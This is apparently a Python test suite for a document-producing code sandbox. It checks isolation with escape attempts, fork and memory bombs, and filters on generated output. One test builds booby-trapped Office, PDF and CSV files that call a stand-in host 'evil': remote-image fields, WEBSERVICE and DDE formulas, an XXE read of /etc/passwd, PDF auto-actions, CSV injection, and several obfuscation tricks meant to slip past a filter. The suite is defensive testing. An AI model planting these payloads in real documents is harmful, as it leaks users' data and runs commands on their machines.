"""Tests du bac à sable, y compris avec du code hostile. Lancés par test.sh dans
un conteneur qui a les mêmes droits que l'app (uid et gid 1001)."""

import base64
import http.client
import json
import socket
import sys
import threading
import time


def post(payload):
    connection = http.client.HTTPConnection("sandbox", timeout=150)
    connection.sock = socket.socket(socket.AF_UNIX)
    connection.sock.connect("/run/sandbox/sandbox.sock")
    connection.request("POST", "/run", json.dumps(payload), {"X-Louis-Sandbox": "1"})
    response = connection.getresponse()
    return response.status, json.loads(response.read())


def run(code, files=()):
    status, result = post({"code": code, "files": [
        {"name": n, "data": base64.b64encode(d).decode()} for n, d in files]})
    assert status == 200, result
    return result


def names(result):
    return sorted(f["name"] for f in result["files"])


def test_documents_office_et_graphiques():
    r = run("""
import docx, openpyxl, pptx, io
from openpyxl.chart import BarChart, Reference
from pptx.chart.data import CategoryChartData
from pptx.enum.chart import XL_CHART_TYPE
from pptx.util import Inches
import matplotlib.pyplot as plt, pandas as pd
from reportlab.pdfgen import canvas
d = docx.Document(); d.add_heading('Titre'); d.add_table(2, 2); d.save('output/note.docx')
w = openpyxl.Workbook(); s = w.active
for row in (['Poste', 'Montant'], ['A', 10], ['B', 20]): s.append(row)
s['B4'] = '=SUM(B2:B3)'
s['A5'] = '=HYPERLINK("https://example.org", "lien")'
c = BarChart(); c.add_data(Reference(s, min_col=2, min_row=1, max_row=3), titles_from_data=True); s.add_chart(c, 'D2')
w.save('output/calcul.xlsx')
p = pptx.Presentation(); sl = p.slides.add_slide(p.slide_layouts[5]); sl.shapes.title.text = 'Bonjour'
cd = CategoryChartData(); cd.categories = ['x', 'y']; cd.add_series('s', (1, 2))
sl.shapes.add_chart(XL_CHART_TYPE.PIE, Inches(1), Inches(2), Inches(4), Inches(3), cd)
p.save('output/plan.pptx')
plt.plot([1, 3, 2]); plt.title('Évolution'); plt.savefig('output/courbe.png')
k = canvas.Canvas('output/acte.pdf'); k.drawString(100, 700, 'Bonjour'); k.linkURL('https://example.org', (0, 0, 9, 9)); k.save()
pd.DataFrame({'a': [1]}).to_csv('output/data.csv', index=False)
print('terminé')
""")
    assert names(r) == ["acte.pdf", "calcul.xlsx", "courbe.png", "data.csv", "note.docx", "plan.pptx"], r
    assert (r["outcome"], r["stdout"], r["refused"]) == ("ok", "terminé\n", []), r
    print(f"    ({r['ms']} ms)", end="")


def test_fichiers_fournis():
    r = run("import os; print(os.listdir('input'), open('input/été.txt').read())", [("été.txt", "salut".encode())])
    assert r["stdout"] == "['été.txt'] salut\n", r


def test_erreur_lisible():
    r = run("raise ValueError('oups')")
    assert r["outcome"] == "error" and "ValueError: oups" in r["stderr"], r


def test_rien_ne_sort_et_rien_a_voler():
    r = run("""
import os, socket, ctypes, glob
def t(label, f):
    try: print('OUVERT', label, f())
    except BaseException as e: print('ferme', label)
t('inet', lambda: socket.socket())
t('unix', lambda: socket.socket(socket.AF_UNIX))
t('packet', lambda: socket.socket(17, 3))
t('socket superviseur', lambda: os.listdir('/run/sandbox'))
t('docker', lambda: os.stat('/var/run/docker.sock'))
t('root', lambda: os.setuid(0))
t('groupe', lambda: os.setgid(1001))
t('tuer le superviseur', lambda: os.kill(1, 9))
t('env du superviseur', lambda: open('/proc/1/environ').read())
t('modifier le superviseur', lambda: open('/opt/sandbox/sandbox.py', 'a'))
t('tmp', lambda: open('/tmp/x', 'w'))
t('shm', lambda: open('/dev/shm/x', 'w'))
t('mqueue', lambda: open('/dev/mqueue/x', 'w'))
libc = ctypes.CDLL(None, use_errno=True)
def c(name, *a):
    r = getattr(libc, name)(*a)
    if r == -1: raise OSError(name)
    return r
t('shmget', lambda: c('shmget', 1234, 4096, 0o1666))
t('msgget', lambda: c('msgget', 1234, 0o1666))
t('unshare', lambda: c('unshare', 0x10000000))
t('ptrace', lambda: c('ptrace', 0, 0, 0, 0))
t('chroot', lambda: c('chroot', b'/work'))
def binaire():
    import shutil, subprocess
    shutil.copy('/bin/true', 'x'); os.chmod('x', 0o700)
    return subprocess.run(['./x']).returncode
t('binaire depose', binaire)
print('uid', os.getuid(), os.getgroups(), [l.split()[1] for l in open('/proc/self/status') if l.startswith(('CapEff', 'CapPrm', 'CapBnd', 'NoNewPrivs', 'Seccomp:'))])
print('env', sorted(os.environ))
w = [p for d in ('/', '/dev', '/run', '/var', '/var/tmp', '/tmp', '/usr', '/opt', '/etc', '/home', '/mnt', '/proc', '/sys') for p in [d, *glob.glob(d.rstrip('/') + '/*')] if os.access(p, os.W_OK) and not p.startswith('/proc/') and not (p == '/dev/core' and os.stat(p).st_rdev == os.stat('/dev/null').st_rdev)]
print('inscriptible', sorted(set(w)))
""")
    out = r["stdout"]
    assert "OUVERT" not in out and out.count("ferme") == 19, out
    assert "uid 65000 [] ['0000000000000000', '0000000000000000'," in out, out
    # NoNewPrivs actif, filtre seccomp actif (mode 2).
    assert out.split("uid 65000")[1].split("\n")[0].endswith("'1', '2']"), out
    assert "env ['HOME', 'LANG', 'MPLBACKEND', 'MPLCONFIGDIR', 'OMP_NUM_THREADS', 'OPENBLAS_NUM_THREADS', 'PATH', 'TMPDIR']" in out, out
    writable = out.split("inscriptible ")[1]
    extra = set(json.loads(writable.replace("'", '"'))) - {
        "/work", "/dev/null", "/dev/zero", "/dev/full", "/dev/random", "/dev/urandom",
        "/dev/tty", "/dev/ptmx", "/dev/fd", "/dev/stdin", "/dev/stdout", "/dev/stderr", "/dev/pts"}
    assert not extra, extra


def test_rien_ne_passe_a_l_execution_suivante():
    run("""
import os, time, sys
open('output/secret.exe', 'w').write('x'); os.makedirs('a/b'); open('a/b/c', 'w').write('x')
os.chmod('a/b', 0); os.chmod('a', 0); os.chmod('output', 0)
if os.fork() == 0:
    os.setsid()
    if os.fork() == 0:
        while True: time.sleep(1)
    os._exit(0)
""")
    r = run("""
import os
print(sorted(os.listdir('.')), sorted(os.listdir('.tmp')), os.listdir('input'), os.listdir('output'))
print([p for p in os.listdir('/proc') if p.isdigit() and os.stat('/proc/' + p).st_uid == 65000 and int(p) != os.getpid()])
""")
    assert r["stdout"] == "['.tmp', 'input', 'output'] ['main.py', 'mpl', 'stderr', 'stdout'] [] []\n[]\n", r


def test_bombes():
    r = run("import os\nwhile True:\n  try: os.fork()\n  except OSError: pass")
    assert r["outcome"] == "timeout", r
    r = run("x = bytearray(3 << 30)")
    assert "MemoryError" in r["stderr"], r
    r = run("""
import os
for i in range(8):
    if os.fork() == 0:
        x = bytearray(900 << 20)
        for j in range(0, len(x), 4096): x[j] = 1
        import time; time.sleep(30)
for i in range(8): os.wait()
""")
    assert r["outcome"] in ("ok", "killed", "timeout"), r
    r = run("""
for i in range(100):
    with open(f'f{i}', 'wb') as f: f.write(bytes(60 << 20))
""")
    assert "espace disque épuisé" in r["stderr"], r
    r = run("while True: print('x' * 10000)")
    assert len(r["stdout"]) < 30000, len(r["stdout"])
    assert run("print(1)")["stdout"] == "1\n"


def test_sorties_refusees():
    r = run("""
import os, zipfile
o = 'output/'
open(o + 'page.html', 'w').write('<script>'); open(o + 'i.svg', 'w').write('<svg/>')
open(o + 'm.xlsm', 'w').write('x'); open(o + 'faux.png', 'w').write('<html>')
open(o + 'faux.docx', 'w').write('x'); open(o + 'vide.txt', 'w')
os.symlink('/etc/passwd', o + 'lien.txt'); os.mkfifo(o + 'tube.txt'); os.mkdir(o + 'dossier.txt')
with open(o + 'gros.txt', 'wb') as f: f.truncate(26 << 20)
with zipfile.ZipFile(o + 'bombe.docx', 'w', zipfile.ZIP_DEFLATED) as z:
    z.writestr('[Content_Types].xml', '<a/>')
    for i in range(5):
        with z.open(f'w{i}.xml', 'w') as f:
            for _ in range(50): f.write(bytes(1 << 20))
""")
    assert names(r) == [], names(r)
    assert len(r["refused"]) == 11, r["refused"]


def test_fuite_a_l_ouverture_du_fichier():
    code = r"""
import docx, openpyxl, zipfile, io
from docx.oxml import OxmlElement
from docx.oxml.ns import qn
from docx.opc.constants import RELATIONSHIP_TYPE as RT
from pypdf import PdfWriter
from pypdf.generic import *
o = 'output/'
def field(name, *parts):
    d = docx.Document(); run = d.add_paragraph().add_run()
    b = OxmlElement('w:fldChar'); b.set(qn('w:fldCharType'), 'begin'); run._r.append(b)
    for p in parts:
        t = OxmlElement('w:instrText'); t.text = p; run._r.append(t)
    e = OxmlElement('w:fldChar'); e.set(qn('w:fldCharType'), 'end'); run._r.append(e)
    d.save(o + name)
field('champ.docx', ' INCLUDEPIC', 'TURE "http://evil/x.png"')
field('ok_lien.docx', ' HYPERLINK "http://a/link" ')
def rel(name, type_, tag=None, attr=None):
    d = docx.Document(); rid = d.part.relate_to('http://evil/?secret', type_, is_external=True)
    if tag:
        e = OxmlElement(tag); e.set(qn(attr), rid); d.add_paragraph()._p.append(e)
    d.save(o + name)
rel('image.docx', RT.IMAGE); rel('modele.docx', RT.OFFICE_DOCUMENT.replace('officeDocument', 'attachedTemplate'))
rel('deguise.docx', RT.HYPERLINK, 'a:blip', 'r:link')
rel('ok_hyper.docx', RT.HYPERLINK, 'w:hyperlink', 'r:id')
def formula(name, f):
    w = openpyxl.Workbook(); w.active['A1'] = f; w.save(o + name)
formula('web.xlsx', '=_xlfn.WEBSERVICE("http://evil/"&B1)'); formula('img.xlsx', '=IMAGE("http://evil")')
formula('dde.xlsx', "=cmd|'/c calc'!A0"); formula('ok_somme.xlsx', '=SUM(B1:B2)')
def patch(src, name, part, old, new):
    with zipfile.ZipFile(o + src) as a, zipfile.ZipFile(o + name, 'w') as b:
        for i in a.infolist():
            data = a.read(i)
            if i.filename == part:
                assert old in data; data = data.replace(old, new, 1)
            b.writestr(i.filename, data)
patch('ok_somme.xlsx', 'cdata.xlsx', 'xl/worksheets/sheet1.xml', b'SUM(B1:B2)', b'WEB<![CDATA[SER]]><x/>&#86;ICE("http://evil")')
patch('ok_somme.xlsx', 'dtd.xlsx', 'xl/worksheets/sheet1.xml', b'<worksheet', b'<!DOCTYPE a [<!ENTITY x SYSTEM "file:///etc/passwd">]><worksheet')
with zipfile.ZipFile(o + 'ok_somme.xlsx') as a, zipfile.ZipFile(o + 'macro.xlsx', 'w') as b:
    for i in a.infolist(): b.writestr(i.filename, a.read(i))
    b.writestr('xl/vbaProject.bin', b'x')
def pdf(name, f):
    w = PdfWriter(); w.add_blank_page(100, 100); f(w); w.write(o + name)
def action(w, kind, key): w._root_object[NameObject('/OpenAction')] = DictionaryObject({NameObject('/S'): NameObject(kind), NameObject(key): TextStringObject('http://evil')})
pdf('js.pdf', lambda w: action(w, '/JavaScript', '/JS'))
pdf('piece.pdf', lambda w: w.add_attachment('a.exe', b'x'))
pdf('auto.pdf', lambda w: action(w, '/URI', '/URI')); pdf('ok_blanc.pdf', lambda w: None)
# Références indirectes : la valeur dangereuse est dans un autre objet.
def indirect(w):
    action(w, '/URI', '/URI'); root = w._root_object
    root[NameObject('/OpenAction')] = w._add_object(root.raw_get('/OpenAction'))
pdf('auto_indirect.pdf', indirect)
def cible(w): w._root_object[NameObject('/A')] = DictionaryObject({NameObject('/S'): w._add_object(NameObject('/Launch'))})
pdf('type_indirect.pdf', cible)
# Du XML caché sous une extension d'image, de police ou d'imprimante.
def cache(name, ext, data):
    with zipfile.ZipFile(o + 'ok_somme.xlsx') as a, zipfile.ZipFile(o + name, 'w') as b:
        for i in a.infolist():
            d = a.read(i)
            if i.filename == 'xl/_rels/workbook.xml.rels': d = d.replace(b'sheet1.xml', b'sheet1.' + ext)
            if i.filename == 'xl/worksheets/sheet1.xml': b.writestr('xl/worksheets/sheet1.' + ext.decode(), data)
            else: b.writestr(i.filename, d)
piege = '<worksheet><f>WEBSERVICE("http://evil")</f></worksheet>'
cache('xml_png.xlsx', b'png', piege.encode()); cache('xml_police.xlsx', b'odttf', b'\xef\xbb\xbf \n' + piege.encode())
cache('xml_utf16.xlsx', b'fntdata', piege.encode('utf-16')); cache('ps.xlsx', b'png', b'%!PS-Adobe-3.0')
# Attribut leurre de même nom dans un autre espace de noms.
R = 'word/_rels/document.xml.rels'
rel('ok_lien2.docx', RT.HYPERLINK)
with zipfile.ZipFile(o + 'ok_lien2.docx') as z: brut = z.read(R)
patch('ok_lien2.docx', 'leurre.docx', R, b'relationships/hyperlink"', b'relationships/image" xmlns:z="urn:z" z:Type="/hyperlink"')
patch('ok_lien.docx', 'leurre_champ.docx', 'word/document.xml', b'<w:body>', b'<w:body><w:p><w:fldSimple w:instr="INCLUDEPICTURE &quot;http://evil&quot;" xmlns:z="urn:z" z:instr="PAGE"/></w:p>')
# Espace de noms « Strict », et lien cliquable réutilisé comme image.
patch('ok_lien.docx', 'strict.docx', 'word/document.xml', b'<w:body>', b'<w:body><w:p><b:blip xmlns:b="urn:b" xmlns:q="http://purl.oclc.org/ooxml/officeDocument/relationships" q:link="rId1"/></w:p>')
rel('embed.docx', RT.HYPERLINK, 'a:blip', 'r:embed')
# Champ inconnu ou imbriqué, survol, partage réseau, SVG, fonctions d'import.
field('champ_inconnu.docx', ' EMBED x '); field('champ_nu.docx', '"RD" "http://evil"')
field('ok_table.docx', ' TOC \\\\o "1-3" ')
rel('survol.docx', RT.HYPERLINK, 'a:hlinkHover', 'r:id')
patch('ok_hyper.docx', 'partage.docx', R, b'http://evil/', b'file://evil/')
patch('ok_lien.docx', 'svg.docx', 'word/document.xml', b'<w:body>', b'<w:body><s:svg xmlns:s="http://www.w3.org/2000/svg"><s:feImage href="http://evil"/></s:svg>')
patch('ok_lien.docx', 'programme.docx', 'word/document.xml', b'<w:body>', b'<w:body><b:x xmlns:b="urn:b" action="ppaction://program?file=calc"/>')
formula('import.xlsx', '=_xlfn.IMPORTCSV("http://evil")'); formula('eval.xlsx', '=EVALUATE("WEBSER"&"VICE(1)")')
def cle(k, v): return lambda w: w._root_object.update({NameObject('/Z'): DictionaryObject({NameObject(k): v})})
pdf('media.pdf', cle('/Subtype', NameObject('/RichMedia'))); pdf('xfa.pdf', cle('/XFA', ArrayObject()))
def flux(w):
    s = DecodedStreamObject(); s.set_data(b''); s[NameObject('/F')] = TextStringObject('http://evil'); w._root_object[NameObject('/Z')] = w._add_object(s)
pdf('flux.pdf', flux)
# Champs Word : nom fourni par un champ imbriqué, zones que Word ignore, liens.
W = b'<w:r><w:fldChar w:fldCharType="%s"/></w:r>'
deb, sep, fin = W % b'begin', W % b'separate', W % b'end'
def txt(t): return b'<w:r><w:instrText>' + t + b'</w:instrText></w:r>'
def corps(name, xml): patch('ok_lien.docx', name, 'word/document.xml', b'<w:body>', b'<w:body xmlns:mc="http://schemas.openxmlformats.org/markup-compatibility/2006" xmlns:z="urn:z"><w:p>' + xml + b'</w:p>')
mal = txt(b'INCLUDEPICTURE "http://evil"')
corps('imbrique.docx', deb + deb + txt(b'QUOTE INCLUDE') + fin + txt(b'PICTURE "http://evil"') + fin)
corps('dedans.docx', deb + txt(b'IF 1 = 1 ') + deb + mal + fin + fin)
corps('ignore.docx', deb + b'<z:a>' + txt(b'PAGE ') + b'</z:a>' + mal + fin)
corps('autre_ns.docx', deb + b'<w:r><z:instrText>PAGE </z:instrText></w:r>' + mal + fin)
corps('branche.docx', deb + b'<mc:AlternateContent><mc:Choice Requires="z">' + txt(b'PAGE ') + b'</mc:Choice><mc:Fallback>' + mal + b'</mc:Fallback></mc:AlternateContent>' + fin)
corps('efface.docx', deb + b'<w:del>' + txt(b'PAGE ') + b'</w:del>' + mal + fin)
corps('ouvert.docx', deb + mal)
corps('lien_unc.docx', deb + txt(b'HYPERLINK "\\\\\\\\evil\\\\x"') + fin)
corps('ok_champs.docx', deb + txt(b' IF ') + deb + txt(b' PAGE ') + sep + b'<w:r><w:t>1</w:t></w:r>' + fin + txt(b' = 1 "a" "b" ') + sep + fin + deb + txt(b' HYPERLINK \\l "_Toc1" ') + fin
      + b'<mc:AlternateContent><mc:Choice Requires="z">' + deb + txt(b'PAGE') + fin + b'</mc:Choice><mc:Fallback>' + deb + txt(b'PAGE') + fin + b'</mc:Fallback></mc:AlternateContent>')
patch('ok_hyper.docx', 'partage2.docx', R, b'http://evil/', b'/\\evil/')
formula('indirect.xlsx', '=INDIRECT("ht"&"tp://evil")'); formula('lien_unc.xlsx', '=HYPERLINK("//evil/a","x")')
formula('masque.xlsx', '=T[a"b]&INCONNU("x")&T[c"d]')
formula('ok_formules.xlsx', '=IF(\'Feuille (1)\'!A1>0,_xlfn.XLOOKUP(A1,B:B,C:C,"Total (net)"),ROUND(PMT(A1/12,12,-B1),2))&HYPERLINK("https://example.org/"&A1,"voir")&HYPERLINK("#Feuil1!A1","ici")&TEXT(A1,"[h]:mm")')
corps('fraction.docx', deb + b'<m:oMath xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math"><m:f>' + mal + b'</m:f></m:oMath>' + fin)
corps('enfant.docx', deb + txt(b'<z:a>PAGE </z:a>INCLUDEPICTURE "http://evil"') + fin)
corps('lien_calcule.docx', deb + txt(b'HYPERLINK ') + deb + txt(b'QUOTE "x"') + fin + fin)
M = b'http://schemas.openxmlformats.org/officeDocument/2006/math'
corps('branche_math.docx', deb + b'<m:Choice xmlns:m="' + M + b'">' + txt(b'PAGE ') + b'</m:Choice>' + mal + fin)
corps('branche_autre.docx', deb + b'<z:Fallback>' + txt(b'PAGE ') + b'</z:Fallback>' + mal + fin)
corps('lien_simple.docx', deb + txt(b'HYPERLINK ') + b'<w:fldSimple w:instr="QUOTE x"/>' + fin)
corps('texte_lien.docx', deb + txt(b'HYPERLINK "a"') + b'<w:r><w:t>"file://evil"</w:t></w:r>' + sep + fin)
corps('texte_image.docx', deb + b'<w:r><w:t>INCLUDEPICTURE "http://evil"</w:t></w:r>' + sep + fin)
corps('symbole.docx', deb + txt(b'PAGE') + b'<w:r><w:sym w:font="Arial" w:char="0041"/></w:r>' + fin)
corps('ok_equation.docx', b'<m:oMath xmlns:m="http://schemas.openxmlformats.org/officeDocument/2006/math"><m:f><m:num><m:r><m:t>sin(x)</m:t></m:r></m:num><m:den><m:r><m:t>2</m:t></m:r></m:den></m:f></m:oMath>')
patch('ok_somme.xlsx', 'enfant.xlsx', 'xl/worksheets/sheet1.xml', b'SUM(B1:B2)', b'INCON<z:a xmlns:z="urn:z">SUM(</z:a>NUE(1)')
formula('par_nom.xlsx', '=_xlfn.MAP(A1,_xleta.WEBSERVICE)'); formula('par_nom2.xlsx', '=IF(1,_xleta.SUM)')
formula('crochet.xlsx', '=T[a\'[b"c]&INCONNU("x")&T[d"e]')
formula('lien_calcule.xlsx', '=HYPERLINK(CHAR(92)&CHAR(92)&"evil","x")'); formula('lien_colle.xlsx', '=HYPERLINK("fi"&"le://evil","x")')
def lien(u): return lambda w: w._root_object.update({NameObject('/Z'): DictionaryObject({NameObject('/URI'): TextStringObject(u)})})
pdf('lien_unc.pdf', lien('\\\\evil\\x')); pdf('lien_file.pdf', lien('fi\nle://evil')); pdf('ok_lien.pdf', lien('https://example.org'))
# Formules dans un CSV, y compris en français et avec un séparateur choisi.
for name, text in {
    'f1.csv': 'a,b\n1,=WEBSERVICE("http://evil")\n', 'f2.csv': 'a;b\n1;=SERVICEWEB("http://evil")\n',
    'f3.csv': 'sep=#\n1#=IMAGE("http://evil")\n', 'f4.csv': 'a,"=1+\nSERVICEWEB(""http://evil"")"\n',
    'f5.csv': "+cmd|'/c calc'!A0\n", 'f6.csv': 'a\t@SERVICEWEB("x")\n', 'f7.csv': "='\\\\evil\\[a.xlsx]S'!A1\n",
    'ok_nombres.csv': 'a,b\n-12.5,+33 6 00 00 00 00\nligne,"note (page 2), https://a"\n@nom,=\n',
}.items(): open(o + name, 'w').write(text)
"""
    # 10 fichiers au plus par exécution : les piégés d'abord, les témoins ensuite.
    tri = "\nimport glob, os\nfor f in glob.glob(o + '*'):\n    if f.startswith(o + 'ok_') %s: os.remove(f)"
    r, sains = run(code + tri % ""), run(code + tri % "is False" + "\nos.remove(o + 'ok_blanc.pdf')")
    assert (r["outcome"], sains["outcome"]) == ("ok", "ok"), r["stderr"]
    assert names(r) == [], names(r)
    assert len(names(sains)) == 10 and not sains["refused"], sains["refused"]
    assert not [f for f in r["refused"] if "illisible" in f["reason"]], r["refused"]
    print(f"    ({len(r['refused'])} refus)", end="")


def test_une_seule_execution_a_la_fois():
    results = []
    code = "import time, os; print(os.listdir('output')); open('output/a.txt','w').write('x'); time.sleep(1)"
    threads = [threading.Thread(target=lambda: results.append(run(code)), daemon=True) for _ in range(3)]
    started = time.monotonic()
    [t.start() for t in threads]
    [t.join() for t in threads]
    assert time.monotonic() - started > 3
    assert all(r["stdout"] == "[]\n" for r in results), results


def test_annulation():
    s = socket.socket(socket.AF_UNIX)
    s.connect("/run/sandbox/sandbox.sock")
    body = json.dumps({"code": "import time; time.sleep(100)", "files": []})
    s.sendall(f"POST /run HTTP/1.1\r\nHost: x\r\nX-Louis-Sandbox: 1\r\nContent-Length: {len(body)}\r\n\r\n{body}".encode())
    time.sleep(1)
    s.close()
    started = time.monotonic()
    run("pass")
    assert time.monotonic() - started < 4


failed = 0
only = sys.argv[1:]
for name, test in list(globals().items()):
    if name.startswith("test_") and (not only or name in only):
        started = time.monotonic()
        print(name, end="", flush=True)
        try:
            test()
            print(f"  ok  {time.monotonic() - started:.1f}s")
        except Exception as error:
            failed += 1
            print(f"  ÉCHEC\n{type(error).__name__}: {str(error)[:3000]}")
sys.exit(1 if failed else 0)
